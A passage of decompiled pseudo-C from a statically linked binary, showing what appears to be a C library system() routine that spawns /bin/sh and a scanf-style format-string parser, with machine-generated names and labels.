  int iVar2;
  long in_FS_OFFSET;
  bool bVar3;
  uint local_3a0;
  int local_39c;
  undefined *local_398;
  undefined8 *puStack_390;
  int local_388;
  undefined4 local_384;
  undefined1 *local_378;
  undefined **local_370;
  undefined *local_358;
  undefined *puStack_350;
  undefined *local_348;
  undefined8 uStack_340;
  undefined8 local_338;
  undefined1 local_328 [128];
  ulong local_2a8 [16];
  undefined8 local_228;
  ulong local_220 [16];
  undefined4 local_1a0;
  undefined1 local_188 [344];
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  local_3a0 = 0xffffffff;
  local_228 = 1;
  local_1a0 = 0;
  local_220[0] = 0;
  LOCK();
  bVar3 = DAT_0055ec40 == 0;
  if (bVar3) {
    DAT_0055ec40 = 1;
  }
  UNLOCK();
  if (!bVar3) {
    FUN_00433a80(&DAT_0055ec40);
  }
  iVar2 = DAT_0055ec44 + 1;
  bVar3 = DAT_0055ec44 == 0;
  DAT_0055ec44 = iVar2;
  if (bVar3) {
    FUN_00420240(2,&local_228,&DAT_0055ed00);
    FUN_00420240(3,&local_228,&DAT_0055ec60);
  }
  iVar2 = DAT_0055ec40;
  LOCK();
  DAT_0055ec40 = 0;
  UNLOCK();
  if (1 < iVar2) {
    FUN_00433b40(&DAT_0055ec40);
  }
  local_220[0] = local_220[0] | 0x10000;
  FUN_00482f70(0,local_220,local_328);
  local_2a8[0] = (ulong)(DAT_0055ed00 != 1) * 2;
  if (DAT_0055ec60 != 1) {
    local_2a8[0] = local_2a8[0] | 4;
  }
  FUN_00458950(local_188);
  FUN_00458a00(local_188,local_328);
  FUN_00458990(local_188,local_2a8);
  FUN_004589e0(local_188,0xc);
  local_338 = 0;
  local_358 = PTR_s_sh_0054a980;
  puStack_350 = &DAT_00516878;
  local_348 = &DAT_0051687b;
  uStack_340 = param_1;
  iVar2 = FUN_00458920(&local_39c,"/bin/sh",0,local_188,&local_358,DAT_005636c8);
  FUN_00458940(local_188);
  if (iVar2 == 0) {
    local_384 = 0;
    local_388 = local_39c;
    local_370 = &local_398;
    local_378 = &LAB_00421820;
    local_398 = PTR_DAT_0054a988;
    puStack_390 = &DAT_0055ed00;
    FUN_004339a0(&local_378);
    do {
      iVar1 = FUN_00459ce0(local_39c,&local_3a0,0);
      if (iVar1 != -1) break;
    } while (*(int *)(in_FS_OFFSET + -0x18) == 4);
    if (local_39c != iVar1) {
      local_3a0 = 0xffffffff;
    }
    FUN_004339f0(&local_378);
  }
  else {
    local_3a0 = -(uint)(iVar2 - 0xbU < 2) | 0x7f00;
  }
  LOCK();
  bVar3 = DAT_0055ec40 == 0;
  if (bVar3) {
    DAT_0055ec40 = 1;
  }
  UNLOCK();
  if (!bVar3) {
    FUN_00433a80(&DAT_0055ec40);
  }
  DAT_0055ec44 = DAT_0055ec44 + -1;
  if (DAT_0055ec44 == 0) {
    FUN_00420240(2,&DAT_0055ed00,0);
    FUN_00420240(3,&DAT_0055ec60,0);
  }
  iVar1 = DAT_0055ec40;
  LOCK();
  DAT_0055ec40 = 0;
  UNLOCK();
  if (1 < iVar1) {
    FUN_00433b40(&DAT_0055ec40);
  }
  FUN_00482f70(2,local_328,0);
  if (iVar2 != 0) {
    *(int *)(in_FS_OFFSET + -0x18) = iVar2;
  }
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_0045c240();
  }
  return local_3a0;
}

// ---- FUN_00422230 @ 00422230 ----
int FUN_00422230(uint *******param_1,uint *******param_2,undefined1 (*param_3) [16],uint param_4)

{
  byte bVar1;
  int iVar2;
  uint *****pppppuVar3;
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  undefined8 uVar6;
  undefined1 auVar7 [16];
  byte bVar8;
  char cVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  undefined4 uVar14;
  ulong uVar15;
  undefined8 uVar16;
  uint ******ppppppuVar17;
  byte *pbVar18;
  ulong uVar19;
  undefined2 *puVar20;
  long *plVar21;
  ulong *puVar22;
  undefined4 *puVar23;
  undefined8 *puVar24;
  unkbyte10 *pVar25;
  long lVar26;
  undefined1 *puVar27;
  uint *******pppppppuVar28;
  ulong uVar29;
  uint *******pppppppuVar30;
  uint *******pppppppuVar31;
  uint ******ppppppuVar32;
  uint *******pppppppuVar33;
  undefined1 *puVar34;
  uint uVar35;
  undefined1 uVar36;
  undefined2 uVar37;
  uint uVar38;
  uint *******pppppppuVar39;
  long lVar40;
  uint *******pppppppuVar41;
  uint *******pppppppuVar42;
  code **ppcVar43;
  uint ******ppppppuVar44;
  long in_FS_OFFSET;
  bool bVar45;
  byte bVar46;
  unkbyte10 in_ST0;
  unkbyte10 in_ST1;
  unkbyte10 in_ST2;
  unkbyte10 in_ST3;
  unkbyte10 in_ST4;
  unkbyte10 in_ST5;
  unkbyte10 in_ST6;
  unkbyte10 in_ST7;
  undefined8 extraout_XMM0_Qb;
  undefined1 auStack_738 [8];
  uint ******local_730;
  uint *******local_728;
  int local_720;
  uint local_71c;
  uint *******local_718;
  byte *local_710;
  undefined8 local_708;
  ulong *local_700;
  undefined1 (*local_6f8) [16];
  undefined8 local_6f0;
  uint *******local_6e8;
  uint *******local_6e0;
  uint *******local_6d8;
  ulong local_6d0;
  long local_6c8;
  uint *******local_6c0;
  undefined8 local_6b8;
  uint *******local_6b0;
  uint local_6a8;
  int local_6a4;
  long *local_6a0;
  uint *******local_698;
  uint local_690;
  int local_68c;
  undefined8 local_688;
  long *local_680;
  undefined8 local_678;
  uint *******local_670;
  uint *******local_668;
  code **local_660;
  uint *******local_658;
  undefined8 local_650;
  uint *******local_640;
  code *local_638;
  uint *******local_630;
  undefined8 local_610;
  undefined8 local_608;
  ulong local_600;
  long *plStack_5f8;
  long local_5f0;
  uint ******local_5e8 [10];
  undefined1 local_598 [8];
  long *plStack_590;
  undefined1 local_588 [16];
  undefined1 local_578 [16];
  undefined1 local_568 [16];
  undefined1 local_558 [16];
  uint ******local_548 [21];
  byte local_49e [17];
  uint ******local_48d [2];
  undefined1 local_478 [16];
  uint *******local_468;
  long local_460;
  uint ******local_458 [128];
  undefined1 local_58 [24];
  long local_40;
  
  bVar46 = 0;
  puVar27 = auStack_738;
  puVar34 = auStack_738;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_680 = *(long **)(in_FS_OFFSET + -0x58);
  local_6c8 = *local_680;
  local_600 = *(ulong *)*param_3;
  plStack_5f8 = *(long **)(*param_3 + 8);
  local_5f0 = *(long *)param_3[1];
  local_460 = 0x400;
  local_71c = param_4;
  local_6f8 = param_3;
  local_698 = param_1;
  local_658 = param_2;
  local_468 = local_458;
  if (*(uint *)(param_1 + 0x18) == 0) {
    *(uint *)(param_1 + 0x18) = 0xffffffff;
LAB_004222d3:
    if (((ulong)*param_1 & 4) == 0) {
      if (param_2 != (uint *******)0x0) {
        local_710 = *(byte **)(local_680[1] + 0x38);
        pppppppuVar39 = *(uint ********)(local_680[1] + 0x40);
        local_6c0 = (uint *******)0x0;
        if (*(byte *)pppppppuVar39 != 0) {
          local_6c0 = pppppppuVar39;
        }
        local_638 = FUN_004942b0;
        local_630 = param_1;
        FUN_004339a0(&local_638);
        local_650 = (uint *******)CONCAT44(local_650._4_4_,*(uint *)param_1);
        if ((*(uint *)param_1 & 0x8000) == 0) {
          ppppppuVar17 = param_1[0x11];
          pppppuVar3 = *(uint ******)(in_FS_OFFSET + 0x10);
          if ((DAT_005503e0 == '\0') || (ppppppuVar17[1] != (uint *****)0x0)) {
            if (pppppuVar3 == ppppppuVar17[1]) {
              *(int *)((long)ppppppuVar17 + 4) = *(int *)((long)ppppppuVar17 + 4) + 1;
            }
            else {
              LOCK();
              iVar12 = *(int *)ppppppuVar17;
              if (iVar12 == 0) {
                *(int *)ppppppuVar17 = 1;
              }
              UNLOCK();
              if (iVar12 != 0) {
                FUN_00433a80();
              }
              local_698[0x11][1] = pppppuVar3;
            }
          }
          else {
            *(int *)ppppppuVar17 = 1;
            ppppppuVar17[1] = pppppuVar3;
          }
        }
        local_610 = 0;
        bVar8 = *(byte *)local_658;
        if (bVar8 != 0) {
          uVar15 = 0;
          local_6a4 = 0;
          local_68c = 0;
          local_6e8 = (uint *******)0x0;
          local_6a0 = (long *)0x0;
          local_6e0 = (uint *******)0x0;
          local_6d8 = (uint *******)0x0;
          local_700 = (ulong *)0x0;
          local_650 = (uint *******)((ulong)local_650 & 0xffffffff00000000);
          puVar34 = auStack_738;
          pppppppuVar31 = local_698;
          pppppppuVar39 = (uint *******)0x0;
          local_668 = local_458;
          local_660 = &local_638;
LAB_004223e7:
          pppppppuVar41 = local_658;
          if ((char)bVar8 < '\0') {
            local_670 = (uint *******)CONCAT44(local_670._4_4_,(int)uVar15);
            *(undefined8 *)(puVar34 + -8) = 0x422616;
            uVar16 = thunk_FUN_0043ec50(local_658);
            *(undefined8 *)(puVar34 + -8) = 0x422628;
            iVar12 = FUN_00455b60(pppppppuVar41,uVar16,&local_610);
            pppppppuVar42 = local_670;
            uVar15 = (ulong)local_670 & 0xffffffff;
            if (iVar12 < 1) {
              bVar8 = *(byte *)pppppppuVar41;
              goto LAB_004223f0;
            }
            if ((uint)local_650 != -1) {
              pppppppuVar30 = (uint *******)((long)local_658 + (ulong)(iVar12 - 1) + 1);
              ppppppuVar17 = pppppppuVar31[1];
              pppppppuVar41 = local_658;
              if (pppppppuVar31[2] <= ppppppuVar17) goto LAB_004227c5;
              do {
                pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                uVar11 = (uint)*(byte *)ppppppuVar17;
                pppppppuVar28 = pppppppuVar41;
                while( true ) {
                  ppcVar43 = local_660;
                  pppppppuVar41 = local_668;
                  if (*(byte *)pppppppuVar28 != uVar11) {
                    *(undefined8 *)(puVar34 + -8) = 0x425c9a;
                    FUN_00431cd0(local_698,uVar11 & 0xff);
                    iVar12 = local_68c;
                    goto switchD_00423364_default;
                  }
                  pppppppuVar41 = (uint *******)((long)pppppppuVar28 + 1);
                  if (pppppppuVar30 == pppppppuVar41) {
                    local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                    uVar15 = (ulong)pppppppuVar42 & 0xffffffff;
                    pppppppuVar42 =
                         (uint *******)
                         ((byte *)((long)pppppppuVar28 + (1 - (long)local_658)) +
                         (long)pppppppuVar39);
                    local_658 = pppppppuVar30;
                    goto LAB_00422471;
                  }
                  ppppppuVar17 = pppppppuVar31[1];
                  if (ppppppuVar17 < pppppppuVar31[2]) break;
LAB_004227c5:
                  *(undefined8 *)(puVar34 + -8) = 0x4227cd;
                  uVar11 = FUN_00430d40();
                  pppppppuVar28 = pppppppuVar41;
                  if (uVar11 == 0xffffffff) goto LAB_004227e2;
                }
              } while( true );
            }
            *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
            goto LAB_004227e2;
          }
LAB_004223f0:
          plVar21 = local_680;
          pppppppuVar30 = (uint *******)((long)local_658 + 1);
          iVar13 = (int)uVar15;
          pppppppuVar42 = pppppppuVar39;
          if (bVar8 == 0x25) {
            uVar11 = (uint)*(byte *)((long)local_658 + 1);
            uVar38 = uVar11 - 0x30;
            local_478._8_8_ = (byte *)((long)local_468 + local_460);
            local_478._0_8_ = local_468;
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (9 < uVar38) {
              local_6a8 = 0;
LAB_004226c1:
              local_690 = 0;
              if (local_6c0 == (uint *******)0x0) {
                while ((byte)(uVar11 - 0x27) < 0x23) {
                  pppppppuVar28 = (uint *******)((long)pppppppuVar30 + 1);
                  if ((0x400000009U >> ((ulong)(uVar11 - 0x27) & 0x3f) & 1) == 0) goto LAB_004228c7;
                  if ((char)uVar11 == '*') {
                    local_690 = local_690 | 8;
                  }
                  else if ((char)uVar11 == 'I') {
                    local_690 = local_690 | 0x400;
                  }
                  pppppppuVar30 = pppppppuVar28;
                  uVar11 = (uint)*(byte *)pppppppuVar28;
                }
              }
              else {
                while ((byte)(uVar11 - 0x27) < 0x23) {
                  pppppppuVar28 = (uint *******)((long)pppppppuVar30 + 1);
                  if ((0x400000009U >> ((ulong)(uVar11 - 0x27) & 0x3f) & 1) == 0) goto LAB_004228c7;
                  cVar9 = (char)uVar11;
                  if (cVar9 == '*') {
                    local_690 = local_690 | 8;
                  }
                  else if (cVar9 == 'I') {
                    local_690 = local_690 | 0x400;
                  }
                  else if (cVar9 == '\'') {
                    local_690 = local_690 | 0x80;
                  }
                  pppppppuVar30 = pppppppuVar28;
                  uVar11 = (uint)*(byte *)pppppppuVar28;
                }
              }
              goto LAB_0042297a;
            }
            pppppppuVar28 = (uint *******)((long)local_658 + 2);
            bVar8 = *(byte *)((long)local_658 + 2);
            uVar10 = (uint)bVar8;
            uVar11 = (uint)bVar8;
            pppppppuVar33 = pppppppuVar28;
            if (9 < bVar8 - 0x30) {
LAB_00423282:
              local_6a8 = uVar38;
              if ((char)uVar11 == '$') {
LAB_004225e6:
                uVar11 = (uint)*(byte *)((long)pppppppuVar30 + 2);
                pppppppuVar30 = (uint *******)((long)pppppppuVar30 + 2);
                goto LAB_004226c1;
              }
              local_690 = 0;
              local_6a8 = 0;
              goto LAB_004232a0;
            }
            do {
              pppppppuVar28 = pppppppuVar33;
              if ((int)(0x7fffffff - (uVar10 - 0x30)) < (int)(uVar38 * 10)) break;
              uVar38 = uVar38 * 10 + (uVar10 - 0x30);
              uVar10 = (uint)*(byte *)((long)pppppppuVar33 + 1);
              pppppppuVar28 = (uint *******)((long)pppppppuVar33 + 1);
              pppppppuVar30 = pppppppuVar33;
              uVar11 = uVar10;
              if (9 < uVar10 - 0x30) goto LAB_00423282;
              if (uVar38 == 0xffffffff) goto LAB_004225c3;
              pppppppuVar33 = pppppppuVar28;
            } while ((int)uVar38 < 0xccccccd);
            bVar8 = *(byte *)((long)pppppppuVar28 + 1);
            pppppppuVar30 = pppppppuVar28;
            while( true ) {
              uVar11 = (uint)bVar8;
              pppppppuVar28 = (uint *******)((long)pppppppuVar30 + 1);
              if (9 < uVar11 - 0x30) break;
LAB_004225c3:
              bVar8 = *(byte *)((long)pppppppuVar28 + 1);
              pppppppuVar30 = pppppppuVar28;
            }
            local_6a8 = 0xffffffff;
            if (bVar8 == 0x24) goto LAB_004225e6;
            local_690 = 0;
            local_6a8 = 0;
            uVar38 = 0xffffffff;
            goto LAB_00422980;
          }
          if ((*(byte *)(local_680[0xd] + 1 + (ulong)(uint)bVar8 * 2) & 0x20) != 0) {
            uVar15 = 1;
            local_658 = pppppppuVar30;
            goto LAB_00422471;
          }
          if ((uint)local_650 == -1) {
            *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
            goto LAB_004227e2;
          }
          ppppppuVar17 = pppppppuVar31[1];
          if (ppppppuVar17 < pppppppuVar31[2]) {
            pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
            local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
          }
          else {
            local_658 = (uint *******)CONCAT44(local_658._4_4_,iVar13);
            *(undefined8 *)(puVar34 + -8) = 0x423318;
            local_670 = pppppppuVar30;
            iVar12 = FUN_00430d40();
            iVar13 = (int)local_658;
            local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
            pppppppuVar30 = local_670;
            if (iVar12 == -1) goto LAB_004227e2;
          }
          pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 1);
          if (iVar13 != 0) {
            lVar40 = local_680[0xd];
            if ((*(byte *)(lVar40 + 1 + (long)(int)(uint)local_650 * 2) & 0x20) != 0) {
              do {
                ppppppuVar17 = pppppppuVar31[1];
                if (ppppppuVar17 < pppppppuVar31[2]) {
                  pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                  uVar11 = (uint)*(byte *)ppppppuVar17;
                }
                else {
                  *(undefined8 *)(puVar34 + -8) = 0x4228af;
                  uVar11 = FUN_00430d40();
                  if (uVar11 == 0xffffffff) goto LAB_00422bde;
                  lVar40 = local_680[0xd];
                }
                pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
              } while ((*(byte *)(lVar40 + 1 + (long)(int)uVar11 * 2) & 0x20) != 0);
              local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
            }
          }
          ppcVar43 = local_660;
          pppppppuVar41 = local_668;
          if (bVar8 == (uint)local_650) goto LAB_0042246e;
          *(undefined8 *)(puVar34 + -8) = 0x4233c0;
          FUN_00431cd0(local_698,(uint)local_650 & 0xff);
          iVar12 = local_68c;
          goto switchD_00423364_default;
        }
        local_68c = 0;
        local_6a0 = (long *)0x0;
        local_700 = (ulong *)0x0;
        pppppppuVar41 = local_458;
        ppcVar43 = &local_638;
        iVar12 = local_68c;
        goto switchD_00423364_default;
      }
      *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x16;
      puVar27 = auStack_738;
    }
    else {
      *(undefined4 *)(in_FS_OFFSET + -0x18) = 9;
      puVar27 = auStack_738;
    }
  }
  else if (*(uint *)(param_1 + 0x18) == 0xffffffff) goto LAB_004222d3;
  goto LAB_00422649;
LAB_004228c7:
  uVar38 = uVar11 - 0x30;
  if (9 < uVar38) {
    uVar38 = 0xffffffff;
    goto switchD_004229a5_caseD_4d;
  }
  bVar8 = *(byte *)((long)pppppppuVar30 + 1);
  uVar11 = (uint)bVar8;
  uVar10 = (uint)bVar8;
  if (bVar8 - 0x30 < 10) {
    do {
      if ((int)(0x7fffffff - (uVar10 - 0x30)) < (int)(uVar38 * 10)) break;
      pppppppuVar28 = (uint *******)((long)pppppppuVar28 + 1);
      uVar38 = uVar38 * 10 + (uVar10 - 0x30);
      uVar11 = (uint)*(byte *)pppppppuVar28;
      if (9 < uVar11 - 0x30) goto LAB_004232a0;
      if (uVar38 == 0xffffffff) goto LAB_00422946;
      uVar10 = uVar11;
    } while ((int)uVar38 < 0xccccccd);
    pbVar18 = (byte *)((long)pppppppuVar28 + 1);
    pppppppuVar28 = (uint *******)((long)pppppppuVar28 + 1);
    uVar11 = (uint)*pbVar18;
    pppppppuVar30 = pppppppuVar28;
    if (uVar11 - 0x30 < 10) {
LAB_00422946:
      bVar8 = *(byte *)((long)pppppppuVar28 + 1);
      pppppppuVar30 = (uint *******)((long)pppppppuVar28 + 1);
      pppppppuVar28 = (uint *******)((long)pppppppuVar28 + 2);
      while (uVar11 = (uint)bVar8, uVar11 - 0x30 < 10) {
        bVar8 = *(byte *)pppppppuVar28;
        pppppppuVar30 = pppppppuVar28;
        pppppppuVar28 = (uint *******)((long)pppppppuVar28 + 1);
      }
    }
LAB_0042297a:
    pppppppuVar28 = pppppppuVar30;
    uVar38 = 0xffffffff;
  }
  else {
LAB_004232a0:
    if (uVar38 == 0) {
      uVar38 = 0xffffffff;
    }
  }
LAB_00422980:
  pppppppuVar33 = (uint *******)((long)pppppppuVar28 + 1);
  pppppppuVar30 = pppppppuVar28;
  local_658 = pppppppuVar33;
  switch((char)uVar11) {
  case 'L':
  case 'q':
    uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 1);
    local_690 = local_690 | 3;
    pppppppuVar30 = pppppppuVar33;
    break;
  case 'a':
    bVar8 = *(byte *)((long)pppppppuVar28 + 1);
    uVar10 = (uint)bVar8;
    if ((((bVar8 & 0xf7) == 0x53) || (bVar8 == 0x73)) && ((local_71c & 2) == 0)) {
      local_690 = local_690 | 0x100;
      goto LAB_004229c9;
    }
    goto LAB_00422ac0;
  case 'h':
    uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 1);
    if (*(byte *)((long)pppppppuVar28 + 1) == 0x68) {
      uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 2);
      pppppppuVar30 = (uint *******)((long)pppppppuVar28 + 2);
      local_690 = local_690 | 0x200;
    }
    else {
      local_690 = local_690 | 4;
      pppppppuVar30 = pppppppuVar33;
    }
    break;
  case 'j':
  case 't':
  case 'z':
    local_690 = local_690 | 1;
    uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 1);
    pppppppuVar30 = pppppppuVar33;
    break;
  case 'l':
    uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 1);
    if (*(byte *)((long)pppppppuVar28 + 1) == 0x6c) {
      uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 2);
      local_690 = local_690 | 3;
      pppppppuVar30 = (uint *******)((long)pppppppuVar28 + 2);
    }
    else {
      local_690 = local_690 | 1;
      pppppppuVar30 = pppppppuVar33;
    }
    break;
  case 'm':
    uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 1);
    if (*(byte *)((long)pppppppuVar28 + 1) == 0x6c) {
      uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 2);
      local_690 = local_690 | 0x2001;
      pppppppuVar30 = (uint *******)((long)pppppppuVar28 + 2);
    }
    else {
      local_690 = local_690 | 0x2000;
      pppppppuVar30 = pppppppuVar33;
    }
    break;
  case 'w':
    if (*(byte *)((long)pppppppuVar28 + 1) == 0x66) {
      uVar10 = *(byte *)((long)pppppppuVar28 + 2) - 0x30;
      if (9 < uVar10) goto LAB_00422ccb;
      bVar8 = *(byte *)((long)pppppppuVar28 + 3);
      uVar11 = (uint)bVar8;
      pppppppuVar30 = (uint *******)((long)pppppppuVar28 + 3);
      bVar45 = true;
      uVar35 = (uint)bVar8;
      if (bVar8 - 0x30 < 10) goto LAB_0042380e;
joined_r0x0042a54d:
      uVar11 = uVar35;
      if (uVar10 != 8) goto LAB_00422ccb;
    }
    else {
      uVar10 = *(byte *)((long)pppppppuVar28 + 1) - 0x30;
      if (9 < uVar10) goto LAB_00422ccb;
      uVar11 = (uint)*(byte *)((long)pppppppuVar28 + 2);
      pppppppuVar30 = (uint *******)((long)pppppppuVar28 + 2);
      bVar45 = false;
      uVar35 = uVar11;
      if (9 < uVar11 - 0x30) goto joined_r0x0042a54d;
LAB_0042380e:
      if ((int)(0x7fffffff - (uVar11 - 0x30)) < (int)(uVar10 * 10)) goto LAB_0042384a;
      pppppppuVar30 = (uint *******)((long)pppppppuVar30 + 1);
      uVar10 = uVar10 * 10 + (uVar11 - 0x30);
      uVar11 = (uint)*(byte *)pppppppuVar30;
      if (uVar11 - 0x30 < 10) {
        if (uVar10 != 0xffffffff) goto code_r0x00423842;
        goto LAB_0042386c;
      }
      if (bVar45) {
        if (uVar10 != 0x10) {
          uVar35 = uVar11;
          if ((int)uVar10 < 0x11) goto joined_r0x0042a54d;
          if ((uVar10 - 0x20 & 0xffffffdf) != 0) {
            if ((int)uVar10 < 0x21) goto LAB_00422ccb;
            goto LAB_00427041;
          }
        }
LAB_0042704a:
        local_690 = local_690 | 3;
        break;
      }
      if (uVar10 == 0x20) break;
      if (0x20 < (int)uVar10) {
LAB_00427041:
        if (uVar10 != 0x40) goto LAB_00422ccb;
        goto LAB_0042704a;
      }
      if (uVar10 != 8) {
        if (uVar10 != 0x10) goto LAB_00422ccb;
        local_690 = local_690 | 4;
        break;
      }
    }
    local_690 = local_690 | 0x200;
  }
switchD_004229a5_caseD_4d:
  pppppppuVar33 = pppppppuVar30;
  uVar10 = uVar11;
  if ((char)uVar11 == '\0') goto switchD_00423364_default;
LAB_004229c9:
  local_658 = (uint *******)((long)pppppppuVar33 + 1);
  pppppppuVar28 = pppppppuVar33;
  uVar11 = uVar10;
  if (iVar13 == 0) {
    bVar8 = (byte)(uVar10 - 0x43);
    if ((0x2b < bVar8) || ((0xfffff7fefefffffeU >> ((ulong)(uVar10 - 0x43) & 0x3f) & 1) != 0))
    goto LAB_00422ac0;
    switch(bVar8) {
    case 0:
      goto switchD_00422a0f_caseD_0;
    default:
      goto switchD_00423364_default;
    case 2:
    case 3:
    case 4:
    case 0x1e:
    case 0x22:
    case 0x23:
    case 0x24:
      if ((uint)local_650 == -1) goto LAB_00423c67;
      goto switchD_0042324c_caseD_41;
    case 0x10:
      if ((local_690 & 8) == 0) goto LAB_00422d95;
      uVar11 = 8;
      goto LAB_00422e60;
    case 0x15:
      uVar15 = 0x10;
      break;
    case 0x18:
      goto switchD_00422a0f_caseD_18;
    case 0x1f:
      uVar15 = 2;
      break;
    case 0x20:
      goto switchD_00422a0f_caseD_20;
    case 0x21:
      local_690 = local_690 | 0x40;
      uVar15 = 10;
      break;
    case 0x26:
      local_690 = local_690 | 0x40;
      break;
    case 0x2b:
      goto switchD_00422a0f_caseD_2b;
    }
    if ((uint)local_650 == -1) goto LAB_00423c67;
    goto LAB_004238d7;
  }
LAB_00422ac0:
  local_678 = (uint *******)CONCAT44(local_678._4_4_,*(undefined4 *)(in_FS_OFFSET + -0x18));
  *(undefined4 *)(in_FS_OFFSET + -0x18) = 0;
  if ((uint)local_650 == -1) goto LAB_00422bd5;
  local_650 = (uint *******)CONCAT71(local_650._1_7_,(char)uVar11);
  local_670 = pppppppuVar28;
  do {
    pppppppuVar39 = pppppppuVar42;
    ppppppuVar17 = pppppppuVar31[1];
    if (ppppppuVar17 < pppppppuVar31[2]) {
      pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
      uVar11 = (uint)*(byte *)ppppppuVar17;
    }
    else {
      *(undefined8 *)(puVar34 + -8) = 0x422b77;
      uVar11 = FUN_00430d40();
      if (uVar11 == 0xffffffff) {
        iVar12 = *(int *)(in_FS_OFFSET + -0x18);
        uVar11 = (uint)(byte)local_650;
        pppppppuVar28 = local_670;
        local_6a4 = iVar12;
        goto LAB_00422bd9;
      }
    }
    pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 1);
  } while ((*(byte *)(plVar21[0xd] + 1 + (long)(int)uVar11 * 2) & 0x20) != 0);
  uVar36 = (byte)local_650;
  local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
  local_688 = (uint *******)CONCAT44(local_688._4_4_,uVar38);
  local_6b0 = local_670;
  *(uint *)(in_FS_OFFSET + -0x18) = (uint)local_678;
  local_670 = (uint *******)0xffffffffffffffe8;
  *(undefined8 *)(puVar34 + -8) = 0x42321b;
  FUN_00431cd0();
  pppppppuVar28 = local_6b0;
  pppppppuVar41 = local_668;
  ppcVar43 = local_660;
  iVar12 = local_68c;
  uVar38 = (uint)local_688;
  switch(uVar36) {
  case 0x25:
    ppppppuVar17 = pppppppuVar31[1];
    if (ppppppuVar17 < pppppppuVar31[2]) {
      pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
    }
    else {
      *(undefined8 *)(puVar34 + -8) = 0x426da6;
      iVar12 = FUN_00430d40();
      local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
      if (iVar12 == -1) {
LAB_004227e2:
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
        if (local_68c == 0) {
          local_68c = -1;
          iVar12 = local_68c;
        }
        goto switchD_00423364_default;
      }
    }
    ppcVar43 = local_660;
    pppppppuVar41 = local_668;
    if ((uint)local_650 != 0x25) {
      *(undefined8 *)(puVar34 + -8) = 0x426d99;
      FUN_00431cd0(local_698,(ulong)local_650 & 0xff);
      iVar12 = local_68c;
      goto switchD_00423364_default;
    }
    uVar15 = 0;
    goto LAB_00422471;
  case 0x26:
  case 0x27:
  case 0x28:
  case 0x29:
  case 0x2a:
  case 0x2b:
  case 0x2c:
  case 0x2d:
  case 0x2e:
  case 0x2f:
  case 0x30:
  case 0x31:
  case 0x32:
  case 0x33:
  case 0x34:
  case 0x35:
  case 0x36:
  case 0x37:
  case 0x38:
  case 0x39:
  case 0x3a:
  case 0x3b:
  case 0x3c:
  case 0x3d:
  case 0x3e:
  case 0x3f:
  case 0x40:
  case 0x42:
  case 0x44:
  case 0x48:
  case 0x49:
  case 0x4a:
  case 0x4b:
  case 0x4c:
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x50:
  case 0x51:
  case 0x52:
  case 0x54:
  case 0x55:
  case 0x56:
  case 0x57:
  case 0x59:
  case 0x5a:
  case 0x5c:
  case 0x5d:
  case 0x5e:
  case 0x5f:
  case 0x60:
  case 0x68:
  case 0x6a:
  case 0x6b:
  case 0x6c:
  case 0x6d:
  case 0x71:
  case 0x72:
  case 0x74:
  case 0x76:
  case 0x77:
    goto switchD_00423364_default;
  case 0x41:
  case 0x45:
  case 0x46:
  case 0x47:
  case 0x61:
  case 0x65:
  case 0x66:
  case 0x67:
switchD_0042324c_caseD_41:
    ppppppuVar17 = pppppppuVar31[1];
    if (ppppppuVar17 < pppppppuVar31[2]) {
      pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
LAB_004233f1:
      pppppppuVar41 = local_468;
      uVar11 = 0;
      if (-1 < (int)uVar38) {
        uVar11 = uVar38;
      }
      local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar11 - 1);
      uVar11 = (uint)local_650 - 0x2b;
      if ((uVar11 & 0xfffffffd) == 0) {
        uVar16 = local_478._0_8_;
        uVar6 = local_478._8_8_;
        if (local_478._8_8_ == local_478._0_8_) {
          if ((undefined1 *)local_478._8_8_ != (undefined1 *)0x0) {
            *(undefined8 *)(puVar34 + -8) = 0x428a6c;
            cVar9 = FUN_0043e330(&local_468);
            if (cVar9 == '\0') {
              local_478 = (undefined1  [16])0x0;
            }
            else {
              pbVar18 = (byte *)((long)local_468 + (uVar6 - (long)pppppppuVar41));
              local_478._8_8_ = (byte *)(local_460 + (long)local_468);
              local_478._0_8_ = pbVar18 + 1;
              *pbVar18 = (byte)local_650;
            }
          }
        }
        else {
          local_478._0_8_ = (undefined1 *)(local_478._0_8_ + 1);
          *(byte *)uVar16 = (byte)local_650;
        }
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = local_68c;
